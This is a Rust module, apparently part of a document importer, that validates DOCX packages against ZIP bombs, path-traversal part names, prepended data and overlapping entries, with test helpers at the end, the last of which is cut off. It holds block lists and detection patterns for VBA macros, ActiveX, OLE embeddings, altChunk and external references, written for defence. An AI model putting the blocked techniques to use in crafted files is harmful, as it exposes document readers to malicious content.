use std::{
    collections::{BTreeSet, HashMap},
    io::{self, Cursor, Read, Seek, SeekFrom},
};

use quick_xml::{events::Event, reader::NsReader};
use zip::ZipArchive;

use crate::zip_guard::{
    ZipCentralDirectoryInspection, check_archive_entry_ranges_and_overlap,
    inspect_zip_central_directory, open_zip_archive_known_zero,
};

use super::{
    Diagnostic, DiagnosticSeverity, DocxError, DocxLimits, DocxResult,
    xml::{NamespaceKind, attribute_value, classify_namespace, local_name, validate_safe_xml},
};

const CONTENT_TYPES_PART: &str = "[Content_Types].xml";
const ROOT_RELS_PART: &str = "_rels/.rels";
const DOCUMENT_PART: &str = "word/document.xml";

const DOCUMENT_CONTENT_TYPE: &str =
    "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";
const TEMPLATE_CONTENT_TYPE: &str =
    "application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml";

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum PackageKind {
    Document,
    Template,
    #[default]
    Unknown,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PartInfo {
    pub index: usize,
    pub name: String,
    pub compressed_size: u64,
    pub uncompressed_size: u64,
    pub crc32: u32,
    pub compression_method: String,
    pub is_directory: bool,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct PackageInspection {
    pub package_kind: PackageKind,
    pub archive_bytes: Option<u64>,
    pub total_compressed_bytes: u64,
    pub total_uncompressed_bytes: u64,
    pub parts: Vec<PartInfo>,
    pub diagnostics: Vec<Diagnostic>,
}

impl PackageInspection {
    pub fn is_acceptable(&self) -> bool {
        !self
            .diagnostics
            .iter()
            .any(|item| item.severity == DiagnosticSeverity::Error)
    }

    pub fn ensure_acceptable(&self) -> DocxResult<()> {
        if self.is_acceptable() {
            Ok(())
        } else {
            Err(DocxError::rejected(self.diagnostics.clone()))
        }
    }
}

/// One immutable byte sequence and policy, validated before any import extractor runs.
/// Cache only shared XML parts; decoded media retains its own aggregate limits.
pub(crate) struct ValidatedPackage<'a> {
    archive: ZipArchive<Cursor<&'a [u8]>>,
    inspection: PackageInspection,
    limits: DocxLimits,
    xml_parts: HashMap<String, Vec<u8>>,
}

impl<'a> ValidatedPackage<'a> {
    pub(crate) fn open(bytes: &'a [u8], limits: &DocxLimits) -> DocxResult<Self> {
        let archive_bytes = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
        if let Some(diagnostic) = archive_size_diagnostic(archive_bytes, limits) {
            return Err(DocxError::rejected(vec![diagnostic]));
        }
        let mut source = Cursor::new(bytes);
        let central_directory =
            inspect_zip_central_directory(&mut source, archive_bytes, limits.max_entries)?;
        if central_directory.exceeds_max_entries {
            return Err(DocxError::rejected(vec![too_many_parts_diagnostic(
                central_directory.declared_entry_count,
                limits.max_entries,
            )]));
        }
        if central_directory.prepended_bytes != 0 {
            return Err(DocxError::rejected(vec![prepended_data_diagnostic(
                central_directory.prepended_bytes,
            )]));
        }
        source.set_position(0);
        let mut archive = open_zip_archive_known_zero(source)?;
        let inspection = inspect_archive_with_central_directory(
            &mut archive,
            Some(archive_bytes),
            &central_directory,
            limits,
        )?;
        inspection.ensure_acceptable()?;
        Ok(Self {
            archive,
            inspection,
            limits: limits.clone(),
            xml_parts: HashMap::new(),
        })
    }

    pub(crate) fn inspection(&self) -> &PackageInspection {
        &self.inspection
    }

    pub(super) fn limits(&self) -> &DocxLimits {
        &self.limits
    }

    pub(super) fn xml_part(&mut self, name: &str) -> DocxResult<&[u8]> {
        let limit = self.limits.max_xml_part_bytes;
        self.xml_part_limited(name, limit)
    }

    /// 以不超过全局 `max_xml_part_bytes` 且不超过调用方给定 `limit` 的较小上限读取并缓存 XML 部件。
    pub(super) fn xml_part_limited(&mut self, name: &str, limit: u64) -> DocxResult<&[u8]> {
        let effective_limit = self.limits.max_xml_part_bytes.min(limit);
        if let Some(cached) = self.xml_parts.get(name) {
            if cached.len() as u64 > effective_limit {
                return Err(DocxError::LimitExceeded {
                    resource: name.to_owned(),
                    limit: effective_limit,
                    actual: cached.len() as u64,
                });
            }
        } else {
            let bytes = read_part_limited(&mut self.archive, name, effective_limit)?;
            self.xml_parts.insert(name.to_owned(), bytes);
        }
        Ok(self.xml_parts.get(name).expect("XML was cached above"))
    }

    pub(super) fn read_part(&mut self, name: &str, limit: u64) -> DocxResult<Vec<u8>> {
        read_part_limited(&mut self.archive, name, limit)
    }

    pub(crate) fn read_document(&mut self) -> DocxResult<super::document::ParsedDocument> {
        let limits = self.limits.clone();
        let styles = super::numbering::run_styles(self)?;
        let mut document = super::document::parse_document_with_styles(
            self.xml_part(DOCUMENT_PART)?,
            &limits,
            &styles,
        )?;
        document.diagnostics.extend(
            self.inspection
                .diagnostics
                .iter()
                .filter(|diagnostic| diagnostic.severity != DiagnosticSeverity::Error)
                .cloned(),
        );
        Ok(document)
    }
}

pub(super) fn read_package_bytes<R: Read + Seek>(
    mut source: R,
    limits: &DocxLimits,
) -> DocxResult<Vec<u8>> {
    let declared_size = source.seek(SeekFrom::End(0))?;
    let too_large = |actual| DocxError::LimitExceeded {
        resource: "DOCX archive".to_owned(),
        limit: limits.max_archive_bytes,
        actual,
    };
    if declared_size > limits.max_archive_bytes {
        return Err(too_large(declared_size));
    }
    source.seek(SeekFrom::Start(0))?;
    let capacity = usize::try_from(declared_size).map_err(|_| too_large(declared_size))?;
    let mut bytes = Vec::with_capacity(capacity);
    let copied = source
        .take(limits.max_archive_bytes.saturating_add(1))
        .read_to_end(&mut bytes)? as u64;
    if copied > limits.max_archive_bytes {
        return Err(too_large(copied));
    }
    Ok(bytes)
}

/// Inspects a DOCX reader from byte zero and restores no caller-visible state.
pub fn inspect_docx<R: Read + Seek>(
    mut source: R,
    limits: &DocxLimits,
) -> DocxResult<PackageInspection> {
    let archive_bytes = source.seek(SeekFrom::End(0))?;
    if let Some(diagnostic) = archive_size_diagnostic(archive_bytes, limits) {
        return Ok(PackageInspection {
            archive_bytes: Some(archive_bytes),
            diagnostics: vec![diagnostic],
            ..PackageInspection::default()
        });
    }
    let central_directory =
        inspect_zip_central_directory(&mut source, archive_bytes, limits.max_entries)?;
    if central_directory.exceeds_max_entries {
        return Ok(PackageInspection {
            archive_bytes: Some(archive_bytes),
            diagnostics: vec![too_many_parts_diagnostic(
                central_directory.declared_entry_count,
                limits.max_entries,
            )],
            ..PackageInspection::default()
        });
    }
    if central_directory.prepended_bytes != 0 {
        return Ok(PackageInspection {
            archive_bytes: Some(archive_bytes),
            diagnostics: vec![prepended_data_diagnostic(central_directory.prepended_bytes)],
            ..PackageInspection::default()
        });
    }
    source.seek(SeekFrom::Start(0))?;
    let mut archive = open_zip_archive_known_zero(source)?;
    inspect_archive_with_central_directory(
        &mut archive,
        Some(archive_bytes),
        &central_directory,
        limits,
    )
}

pub(crate) fn too_many_parts_diagnostic(actual: u64, limit: usize) -> Diagnostic {
    Diagnostic::error(
        "DOCX_TOO_MANY_PARTS",
        None::<String>,
        format!("package contains {actual} ZIP entries; the configured limit is {limit}"),
    )
}

pub(crate) fn prepended_data_diagnostic(prepended_bytes: u64) -> Diagnostic {
    Diagnostic::error(
        "DOCX_PREPENDED_DATA",
        None::<String>,
        format!("{prepended_bytes} byte(s) occur before the ZIP package"),
    )
}

pub(crate) fn inspect_archive_with_central_directory<R: Read + Seek>(
    archive: &mut ZipArchive<R>,
    archive_bytes: Option<u64>,
    central_directory: &ZipCentralDirectoryInspection,
    limits: &DocxLimits,
) -> DocxResult<PackageInspection> {
    let mut inspection = PackageInspection {
        archive_bytes,
        ..PackageInspection::default()
    };

    if archive.central_directory_start() != central_directory.central_directory_offset {
        return Err(DocxError::Zip(zip::result::ZipError::InvalidArchive(
            "ZIP archive central directory start disagrees with preflight inspection".into(),
        )));
    }
    if let Some(diagnostic) = archive_bytes.and_then(|size| archive_size_diagnostic(size, limits)) {
        inspection.diagnostics.push(diagnostic);
    }
    if central_directory.exceeds_max_entries || central_directory.total_entries > limits.max_entries
    {
        inspection.diagnostics.push(too_many_parts_diagnostic(
            central_directory.declared_entry_count,
            limits.max_entries,
        ));
        return Ok(inspection);
    }
    if central_directory.has_duplicate_raw_names()
        || central_directory.total_entries != archive.len()
    {
        let duplicate_part = central_directory.duplicate_raw_names.first().cloned();
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_DUPLICATE_PART",
            duplicate_part,
            format!(
                "the central directory declares {} entries ({} duplicate raw name(s)), while the archive exposes {} unique part names; duplicate part names are not allowed",
                central_directory.total_entries,
                central_directory.duplicate_raw_names.len(),
                archive.len()
            ),
        ));
    }
    let prepended_bytes = central_directory.prepended_bytes.max(archive.offset());
    let mut reported_prepended_data = false;
    if prepended_bytes != 0 {
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_PREPENDED_DATA",
            None::<String>,
            format!("{prepended_bytes} byte(s) occur before the ZIP package"),
        ));
        reported_prepended_data = true;
    }
    let effective_archive_bytes =
        archive_bytes.unwrap_or(central_directory.central_directory_offset);
    if check_archive_entry_ranges_and_overlap(
        archive,
        central_directory.central_directory_offset,
        effective_archive_bytes,
    )? {
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_OVERLAPPING_ZIP_ENTRIES",
            None::<String>,
            "two or more ZIP entries share compressed data",
        ));
    }

    let mut exact_names = BTreeSet::new();
    let mut folded_names = BTreeSet::new();
    let mut min_archive_header_start: Option<u64> = None;
    for index in 0..archive.len() {
        let file = archive.by_index_raw(index)?;
        let header_start = file.header_start();
        min_archive_header_start =
            Some(min_archive_header_start.map_or(header_start, |min| min.min(header_start)));
        let name = file.name().to_owned();
        let compressed_size = file.compressed_size();
        let uncompressed_size = file.size();
        let is_directory = file.is_dir();

        inspection.total_compressed_bytes = inspection
            .total_compressed_bytes
            .saturating_add(compressed_size);
        inspection.total_uncompressed_bytes = inspection
            .total_uncompressed_bytes
            .saturating_add(uncompressed_size);

        if let Some(reason) = invalid_part_name(&file) {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_UNSAFE_PART_NAME",
                Some(name.clone()),
                reason,
            ));
        }
        if file.encrypted() {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_ENCRYPTED_PART",
                Some(name.clone()),
                "encrypted ZIP entries are not supported",
            ));
        }
        if file.is_symlink() {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_SYMLINK_PART",
                Some(name.clone()),
                "symbolic links are not valid DOCX package parts",
            ));
        }
        let exact_name_is_new = exact_names.insert(name.clone());
        if !exact_name_is_new {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_DUPLICATE_PART",
                Some(name.clone()),
                "the package contains the same part name more than once",
            ));
        }
        if exact_name_is_new && !folded_names.insert(name.to_ascii_lowercase()) {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_AMBIGUOUS_PART_CASE",
                Some(name.clone()),
                "two part names differ only by ASCII letter case",
            ));
        }

        let part_limit = limits.part_limit(&name);
        if uncompressed_size > part_limit {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_PART_TOO_LARGE",
                Some(name.clone()),
                format!(
                    "part expands to {uncompressed_size} bytes; its limit is {part_limit} bytes"
                ),
            ));
        }
        if compressed_size > 0
            && uncompressed_size >= 1024 * 1024
            && uncompressed_size / compressed_size > limits.suspicious_compression_ratio
        {
            inspection.diagnostics.push(Diagnostic::warning(
                "DOCX_SUSPICIOUS_COMPRESSION_RATIO",
                Some(name.clone()),
                format!(
                    "declared compression ratio is approximately {}:1",
                    uncompressed_size / compressed_size
                ),
            ));
        }

        if let Some(reason) = active_part_reason(&name, limits) {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_ACTIVE_CONTENT_PART",
                Some(name.clone()),
                reason,
            ));
        }

        inspection.parts.push(PartInfo {
            index,
            name,
            compressed_size,
            uncompressed_size,
            crc32: file.crc32(),
            compression_method: format!("{:?}", file.compression()),
            is_directory,
        });
    }

    if !reported_prepended_data
        && let Some(min_header_start) = min_archive_header_start
        && min_header_start > 0
    {
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_PREPENDED_DATA",
            None::<String>,
            format!("{min_header_start} byte(s) occur before the ZIP package"),
        ));
    }

    if inspection.total_uncompressed_bytes > limits.max_total_uncompressed_bytes {
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_TOTAL_UNCOMPRESSED_TOO_LARGE",
            None::<String>,
            format!(
                "parts expand to {} bytes in total; the configured limit is {} bytes",
                inspection.total_uncompressed_bytes, limits.max_total_uncompressed_bytes
            ),
        ));
    }

    for required in [CONTENT_TYPES_PART, ROOT_RELS_PART, DOCUMENT_PART] {
        if !exact_names.contains(required) {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_REQUIRED_PART_MISSING",
                Some(required),
                "required OPC/DOCX part is missing",
            ));
        }
    }

    // Do not decompress a package whose container metadata has already failed
    // policy checks.  In particular, overlapping entries must never be read.
    if !inspection.is_acceptable() {
        return Ok(inspection);
    }

    // 严格按单成员与整包解压上限有界消耗流，防止伪造中央目录未压缩长度绕过前置配额导致 CPU/磁盘炸弹。
    let mut actual_total_uncompressed = 0u64;
    for part in &inspection.parts {
        if part.is_directory {
            continue;
        }
        let part_limit = limits.part_limit(&part.name);
        let remaining_total = limits
            .max_total_uncompressed_bytes
            .saturating_sub(actual_total_uncompressed);
        let cap = part_limit.min(remaining_total);
        let mut file = archive.by_index(part.index)?;
        let copied = io::copy(
            &mut file.by_ref().take(cap.saturating_add(1)),
            &mut io::sink(),
        )?;
        if copied > cap {
            let (resource, limit, actual) = if copied > part_limit {
                (part.name.clone(), part_limit, copied)
            } else {
                (
                    "DOCX total uncompressed bytes".to_owned(),
                    limits.max_total_uncompressed_bytes,
                    actual_total_uncompressed.saturating_add(copied),
                )
            };
            return Err(DocxError::LimitExceeded {
                resource,
                limit,
                actual,
            });
        }
        if copied != part.uncompressed_size {
            return Err(DocxError::Zip(zip::result::ZipError::InvalidArchive(
                "uncompressed size does not match the central directory".into(),
            )));
        }
        actual_total_uncompressed = actual_total_uncompressed.saturating_add(copied);
    }

    let content_types = read_part_limited(archive, CONTENT_TYPES_PART, limits.max_xml_part_bytes)?;
    match parse_content_types(&content_types, limits) {
        Ok(kind) => inspection.package_kind = kind,
        Err(error) => inspection.diagnostics.push(Diagnostic::error(
            "DOCX_CONTENT_TYPES_INVALID",
            Some(CONTENT_TYPES_PART),
            error.to_string(),
        )),
    }

    let relationship_parts = inspection
        .parts
        .iter()
        .filter(|part| !part.is_directory && part.name.to_ascii_lowercase().ends_with(".rels"))
        .map(|part| part.name.clone())
        .collect::<Vec<_>>();
    for part_name in relationship_parts {
        let rels = read_part_limited(archive, &part_name, limits.max_xml_part_bytes)?;
        if let Err(error) =
            scan_relationships(&rels, &part_name, limits, &mut inspection.diagnostics)
        {
            inspection.diagnostics.push(Diagnostic::error(
                "DOCX_RELATIONSHIPS_INVALID",
                Some(part_name),
                error.to_string(),
            ));
        }
    }

    let document = read_part_limited(archive, DOCUMENT_PART, limits.max_xml_part_bytes)?;
    if let Err(error) = scan_document_security(&document, limits, &mut inspection.diagnostics) {
        inspection.diagnostics.push(Diagnostic::error(
            "DOCX_DOCUMENT_XML_INVALID",
            Some(DOCUMENT_PART),
            error.to_string(),
        ));
    }

    Ok(inspection)
}

pub(crate) fn read_part_limited<R: Read + Seek>(
    archive: &mut ZipArchive<R>,
    part_name: &str,
    limit: u64,
) -> DocxResult<Vec<u8>> {
    let mut file = archive.by_name(part_name)?;
    if file.size() > limit {
        return Err(DocxError::LimitExceeded {
            resource: part_name.to_owned(),
            limit,
            actual: file.size(),
        });
    }
    let capacity = usize::try_from(file.size()).map_err(|_| DocxError::LimitExceeded {
        resource: part_name.to_owned(),
        limit,
        actual: file.size(),
    })?;
    let mut bytes = Vec::with_capacity(capacity);
    let copied = (&mut file)
        .take(limit.saturating_add(1))
        .read_to_end(&mut bytes)? as u64;
    if copied > limit {
        return Err(DocxError::LimitExceeded {
            resource: part_name.to_owned(),
            limit,
            actual: copied,
        });
    }
    Ok(bytes)
}

pub(crate) fn archive_size_diagnostic(
    archive_bytes: u64,
    limits: &DocxLimits,
) -> Option<Diagnostic> {
    (archive_bytes > limits.max_archive_bytes).then(|| {
        Diagnostic::error(
            "DOCX_ARCHIVE_TOO_LARGE",
            None::<String>,
            format!(
                "package is {archive_bytes} bytes; the configured limit is {} bytes",
                limits.max_archive_bytes
            ),
        )
    })
}

fn invalid_part_name<R: Read + ?Sized>(file: &zip::read::ZipFile<'_, R>) -> Option<String> {
    let name = file.name();
    if file.enclosed_name().is_none() {
        return Some("part name is absolute, contains NUL, or escapes the package root".to_owned());
    }
    if std::str::from_utf8(file.name_raw()).is_err() {
        return Some("part name is not UTF-8".to_owned());
    }
    if name.is_empty() || name.starts_with('/') || name.starts_with('\\') {
        return Some("part name is empty or absolute".to_owned());
    }
    if name.contains('\\') || name.contains(':') || name.contains('?') || name.contains('#') {
        return Some("part name contains a forbidden URI/path character".to_owned());
    }
    let lower = name.to_ascii_lowercase();
    if lower.contains("%00") || lower.contains("%2f") || lower.contains("%5c") {
        return Some("part name contains an encoded path separator or NUL".to_owned());
    }
    let trimmed = name.trim_end_matches('/');
    if trimmed.is_empty()
        || trimmed
            .split('/')
            .any(|segment| segment.is_empty() || segment == "." || segment == "..")
    {
        return Some("part name contains an empty, '.' or '..' segment".to_owned());
    }
    None
}

fn active_part_reason(name: &str, limits: &DocxLimits) -> Option<&'static str> {
    let lower = name.to_ascii_lowercase();
    if lower.ends_with("vbaproject.bin") || lower.contains("/vba/") {
        Some("VBA macro projects are not allowed")
    } else if lower.starts_with("word/activex/") || lower.contains("/activex/") {
        Some("ActiveX controls are not allowed")
    } else if lower.starts_with("word/embeddings/") {
        (!limits.allow_mathtype_ole).then_some("embedded OLE/package objects are not allowed")
    } else if lower.contains("/embeddings/") {
        Some("embedded OLE/package objects are not allowed")
    } else if lower.starts_with("_xmlsignatures/") || lower.ends_with("origin.sigs") {
        Some("digital-signature package parts are not preserved by this workflow")
    } else {
        None
    }
}

pub(crate) fn parse_content_types(xml: &[u8], limits: &DocxLimits) -> DocxResult<PackageKind> {
    validate_safe_xml(xml, CONTENT_TYPES_PART, limits)?;
    let mut reader = NsReader::from_reader(xml);
    reader.config_mut().trim_text(false);
    let mut buffer = Vec::new();
    let mut main_type = None;
    loop {
        let event = reader
            .read_event_into(&mut buffer)
            .map_err(|error| DocxError::xml(CONTENT_TYPES_PART, reader.error_position(), error))?;
        match event {
            Event::Start(ref start) | Event::Empty(ref start) => {
                let namespace = {
                    let (namespace, _) = reader.resolver().resolve_element(start.name());
                    classify_namespace(namespace)
                };
                let local = local_name(start);
                if namespace == NamespaceKind::ContentTypes
                    && (local == b"Override" || local == b"Default")
                {
                    let content_type = attribute_value(
                        &reader,
                        start,
                        b"ContentType",
                        Some(NamespaceKind::Unbound),
                        CONTENT_TYPES_PART,
                    )?;
                    if content_type
                        .as_deref()
                        .is_some_and(|value| is_active_content_type(value, limits))
                    {
                        return Err(DocxError::xml(
                            CONTENT_TYPES_PART,
                            reader.buffer_position(),
                            format!(
                                "active or macro-enabled content type is not allowed: {}",
                                content_type.unwrap_or_default()
                            ),
                        ));
                    }
                    if local == b"Override" {
                        let part_name = attribute_value(
                            &reader,
                            start,
                            b"PartName",
                            Some(NamespaceKind::Unbound),
                            CONTENT_TYPES_PART,
                        )?;
                        if part_name.as_deref() == Some("/word/document.xml") {
                            main_type = content_type;
                        }
                    }
                }
            }
            Event::Eof => break,
            _ => {}
        }
        buffer.clear();
    }

    match main_type.as_deref() {
        Some(DOCUMENT_CONTENT_TYPE) => Ok(PackageKind::Document),
        Some(TEMPLATE_CONTENT_TYPE) => Ok(PackageKind::Template),
        Some(other) => Err(DocxError::xml(
            CONTENT_TYPES_PART,
            0,
            format!("unsupported main document content type: {other}"),
        )),
        None => Err(DocxError::xml(
            CONTENT_TYPES_PART,
            0,
            "missing content type override for /word/document.xml",
        )),
    }
}

fn is_active_content_type(content_type: &str, limits: &DocxLimits) -> bool {
    let lower = content_type.to_ascii_lowercase();
    lower.contains("macroenabled")
        || lower.contains("vbaproject")
        || lower.contains("activex")
        || (lower.contains("oleobject") && !limits.allow_mathtype_ole)
}

pub(crate) fn scan_relationships(
    xml: &[u8],
    part_name: &str,
    limits: &DocxLimits,
    diagnostics: &mut Vec<Diagnostic>,
) -> DocxResult<()> {
    validate_safe_xml(xml, part_name, limits)?;
    let mut reader = NsReader::from_reader(xml);
    reader.config_mut().trim_text(false);
    let mut buffer = Vec::new();
    let mut root_office_document = false;
    loop {
        let event = reader
            .read_event_into(&mut buffer)
            .map_err(|error| DocxError::xml(part_name, reader.error_position(), error))?;
        if let Event::Start(ref start) | Event::Empty(ref start) = event {
            let namespace = {
                let (namespace, _) = reader.resolver().resolve_element(start.name());
                classify_namespace(namespace)
            };
            if namespace == NamespaceKind::Relationships && local_name(start) == b"Relationship" {
                let relationship_type = attribute_value(
                    &reader,
                    start,
                    b"Type",
                    Some(NamespaceKind::Unbound),
                    part_name,
                )?
                .unwrap_or_default();
                let target = attribute_value(
                    &reader,
                    start,
                    b"Target",
                    Some(NamespaceKind::Unbound),
                    part_name,
                )?
                .unwrap_or_default();
                let target_mode = attribute_value(
                    &reader,
                    start,
                    b"TargetMode",
                    Some(NamespaceKind::Unbound),
                    part_name,
                )?;
                let lower_type = relationship_type.to_ascii_lowercase();

                if part_name == ROOT_RELS_PART && lower_type.ends_with("/officedocument") {
                    root_office_document = target.trim_start_matches('/') == DOCUMENT_PART
                        && !target_mode
                            .as_deref()
                            .is_some_and(|mode| mode.eq_ignore_ascii_case("external"));
                }

                let is_external = target_mode
                    .as_deref()
                    .is_some_and(|mode| mode.eq_ignore_ascii_case("external"));
                if is_external
                    && is_ignored_header_footer_external_image(part_name, &lower_type, limits)
                {
                    diagnostics.push(Diagnostic::warning(
                        "DOCX_HEADER_FOOTER_EXTERNAL_IMAGE_IGNORED",
                        Some(part_name),
                        "页眉或页脚中的外部图片不属于题目内容，导入时已忽略。",
                    ));
                } else if is_external {
                    diagnostics.push(Diagnostic::error(
                        "DOCX_EXTERNAL_RELATIONSHIP",
                        Some(part_name),
                        format!("文档包含外部引用，当前不支持导入；请先解除引用或将内容嵌入文件：{target}"),
                    ));
                }
                let forbidden_relationship = [
                    "/package",
                    "/afchunk",
                    "/attachedtemplate",
                    "/vbaproject",
                    "/control",
                ]
                .iter()
                .any(|suffix| lower_type.ends_with(suffix))
                    || (lower_type.ends_with("/oleobject") && !limits.allow_mathtype_ole);
                if forbidden_relationship {
                    diagnostics.push(Diagnostic::error(
                        "DOCX_ACTIVE_RELATIONSHIP",
                        Some(part_name),
                        format!("文档包含不支持的活动内容关联：{relationship_type}"),
                    ));
                }
            }
        }
        if matches!(event, Event::Eof) {
            break;
        }
        buffer.clear();
    }

    if part_name == ROOT_RELS_PART && !root_office_document {
        diagnostics.push(Diagnostic::error(
            "DOCX_OFFICE_DOCUMENT_RELATIONSHIP_MISSING",
            Some(part_name),
            "root relationships do not point to word/document.xml",
        ));
    }
    Ok(())
}

fn is_ignored_header_footer_external_image(
    part_name: &str,
    relationship_type: &str,
    limits: &DocxLimits,
) -> bool {
    if !limits.allow_ignored_header_footer_external_images || !relationship_type.ends_with("/image")
    {
        return false;
    }
    let lower = part_name.to_ascii_lowercase();
    let Some(file_name) = lower.strip_prefix("word/_rels/") else {
        return false;
    };
    let Some(stem) = file_name.strip_suffix(".xml.rels") else {
        return false;
    };
    let Some(number) = stem
        .strip_prefix("header")
        .or_else(|| stem.strip_prefix("footer"))
    else {
        return false;
    };
    !number.is_empty() && number.bytes().all(|byte| byte.is_ascii_digit())
}

fn scan_document_security(
    xml: &[u8],
    limits: &DocxLimits,
    diagnostics: &mut Vec<Diagnostic>,
) -> DocxResult<()> {
    validate_safe_xml(xml, DOCUMENT_PART, limits)?;
    let mut reader = NsReader::from_reader(xml);
    let mut buffer = Vec::new();
    loop {
        let event = reader
            .read_event_into(&mut buffer)
            .map_err(|error| DocxError::xml(DOCUMENT_PART, reader.error_position(), error))?;
        if let Event::Start(ref start) | Event::Empty(ref start) = event {
            let namespace = {
                let (namespace, _) = reader.resolver().resolve_element(start.name());
                classify_namespace(namespace)
            };
            if namespace == NamespaceKind::Word && local_name(start) == b"altChunk" {
                diagnostics.push(Diagnostic::error(
                    "DOCX_ALT_CHUNK",
                    Some(DOCUMENT_PART),
                    "altChunk can import external HTML or document content and is not allowed",
                ));
            }
        }
        if matches!(event, Event::Eof) {
            break;
        }
        buffer.clear();
    }
    Ok(())
}

#[cfg(test)]
pub(crate) mod test_support {
    use std::io::{Cursor, Write};

    use zip::{ZipWriter, write::SimpleFileOptions};

    pub(crate) const CONTENT_TYPES: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#;

    pub(crate) const ROOT_RELS: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;

    pub(crate) fn minimal_docx(document_xml: &str) -> Vec<u8> {
        package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", document_xml.as_bytes()),
            ("word/styles.xml", b"<w:styles xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"/>"),
        ])
    }

    pub(crate) fn package_with_entries(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let cursor = Cursor::new(Vec::new());
        let mut writer = ZipWriter::new(cursor);
        let options =
            SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        for (name, bytes) in entries {
            writer.start_file(*name, options).unwrap();
            writer.write_all(bytes).unwrap();
        }
        writer.finish().unwrap().into_inner()
    }

    pub(crate) fn rename_zip_entry(bytes: &mut [u8], from: &str, to: &str) {
        assert_eq!(
            from.len(),
            to.len(),
            "ZIP entry names must have equal lengths for an in-place test mutation"
        );

        let offsets = bytes
            .windows(from.len())
            .enumerate()
            .filter_map(|(offset, window)| (window == from.as_bytes()).then_some(offset))
            .collect::<Vec<_>>();
        assert_eq!(
            offsets.len(),
            2,
            "expected the entry name once in its local header and once in the central directory"
        );

        for offset in offsets {
            bytes[offset..offset + to.len()].copy_from_slice(to.as_bytes());
        }
    }
}

#[cfg(test)]
mod tests {
    use std::io::Cursor;

    use crate::zip_guard::{
        AES_EXTRA_FIELD_HEADER_ID, EXTENDED_TIMESTAMP_EXTRA_FIELD_HEADER_ID,
        NTFS_EXTRA_FIELD_HEADER_ID, UNICODE_COMMENT_EXTRA_FIELD_HEADER_ID,
        UNICODE_PATH_EXTRA_FIELD_HEADER_ID, ZIP_CENTRAL_DIRECTORY_HEADER_BYTES,
        ZIP_CENTRAL_DIRECTORY_HEADER_SIGNATURE, ZIP_COMPRESSION_METHOD_AES,
        ZIP_END_OF_CENTRAL_DIRECTORY_BYTES, ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE,
        ZIP_LOCAL_FILE_HEADER_BYTES, ZIP64_EOCD_LOCATOR_SIGNATURE, ZIP64_EOCD_RECORD_SIGNATURE,
        ZIP64_EXTRA_FIELD_HEADER_ID, crc32_ieee, read_le_u16, read_le_u32,
    };

    use super::{test_support::*, *};

    #[test]
    fn shared_import_package_preserves_text_tables_images_and_formulas() {
        let xml = r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
            xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"
            xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"
            xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><w:body>
            <w:p><w:r><w:t>Hello</w:t></w:r><w:r><w:drawing><a:blip r:embed="rImg"/></w:drawing></w:r>
            <m:oMath><m:r><m:t>x</m:t></m:r></m:oMath><w:r><w:t>world</w:t></w:r></w:p>
            <w:tbl><w:tr><w:tc><w:p><w:r><w:t>cell</w:t></w:r></w:p></w:tc></w:tr></w:tbl>
            </w:body></w:document>"#;
        let rels = br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rImg" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image.png"/>
            </Relationships>"#;
        let mut png_bytes = Vec::new();
        {
            let mut encoder = png::Encoder::new(&mut png_bytes, 1, 1);
            encoder.set_color(png::ColorType::Rgb);
            encoder
                .write_header()
                .unwrap()
                .write_image_data(&[255, 255, 255])
                .unwrap();
        }
        let bytes = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            (DOCUMENT_PART, xml.as_bytes()),
            ("word/_rels/document.xml.rels", rels),
            ("word/media/image.png", &png_bytes),
        ]);
        let limits = DocxLimits {
            allow_mathtype_ole: true,
            ..DocxLimits::default()
        };
        let mut package = ValidatedPackage::open(&bytes, &limits).unwrap();
        let document = package.read_document().unwrap();
        let images = crate::docx::read_images_from_package(&mut package).unwrap();
        let formulas = crate::docx::read_omml_from_document(&document).unwrap();
        assert!(
            crate::docx::read_mathtype_from_package(&mut package)
                .unwrap()
                .is_empty()
        );
        assert_eq!(document.paragraphs[0].logical_text, "Hello\u{fffc}world");
